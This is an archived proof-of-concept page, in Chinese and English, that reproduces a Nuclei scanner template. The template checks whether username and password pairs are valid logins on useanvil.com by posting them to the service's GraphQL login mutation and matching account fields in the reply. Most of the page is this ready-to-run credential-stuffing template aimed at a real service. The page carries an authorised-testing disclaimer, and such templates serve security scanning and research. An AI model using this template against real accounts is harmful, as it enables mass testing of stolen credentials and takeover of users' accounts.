---
title: 'avnil-pdf-generator-check: useanvil.com Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: avnil-pdf-generator-check
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/avnil-pdf-generator-check.yaml
biupoc_url: https://poc.biu.life/ti/fAiqzmQ8iJNFGy58wR79O3CvVZ9SA_H6z5IZ8oUFOk0TXtwI-tyBI4OFxt-7kKtRxgfE1OwPvP6_2_Fw13GeN4YOpuRlPdX0fQ
references:
- https://www.scribd.com/document/750003702/nykaa
- https://app.useanvil.com/
- https://www.useanvil.com/products/pdf-generation-api/
- https://www.useanvil.com/products/pdf-services/
- https://www.useanvil.com/docs/api/generate-pdf/
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# avnil-pdf-generator-check: useanvil.com Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fAiqzmQ8iJNFGy58wR79O3CvVZ9SA_H6z5IZ8oUFOk0TXtwI-tyBI4OFxt-7kKtRxgfE1OwPvP6_2_Fw13GeN4YOpuRlPdX0fQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：avnil-pdf-generator-check
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid avnil pdf generator account.

## PoC

```yaml
id: avnil-pdf-generator-check

info:
  name: useanvil.com Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid avnil pdf generator account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
  tags: cloud,creds-stuffing,login-check,avnil-pdf,vuln

self-contained: true

http:
  - raw:
      - |
        POST https://graphql.useanvil.com/ HTTP/1.1
        Host: graphql.useanvil.com
        Content-Length: 367
        Content-Type: application/json

        {"operationName":"LoginMutation","variables":{"email":"{{username}}","password":"{{password}}"},"query":"mutation LoginMutation($email: String, $password: String) {\n  login(email: $email, password: $password) {\n    eid\n    firstName\n    lastName\n    email\n    preferences {\n      require2FA\n      __typename\n    }\n    extra\n    __typename\n  }\n}\n"}

    extractors:
      - type: dsl
        dsl:
          - username
          - password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"email":"'
          - '"eid":"'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f25756a6fd701d7dce016ebe83d43573e2d3bd143de924cd6d2786d0ccfb3fa602205bd1544724388a336cba6887926237c3b7e05a97300ac65a8a5052ac05c50ab5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avnil-pdf-generator-check-useanvil-com-login-check.yaml`](../../pocs/2025/2025_avnil-pdf-generator-check-useanvil-com-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/avnil-pdf-generator-check.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://app.useanvil.com/
- https://www.useanvil.com/products/pdf-generation-api/
- https://www.useanvil.com/products/pdf-services/
- https://www.useanvil.com/docs/api/generate-pdf/
- https://www.piwheels.org/logs/0000/1146/3624.txt
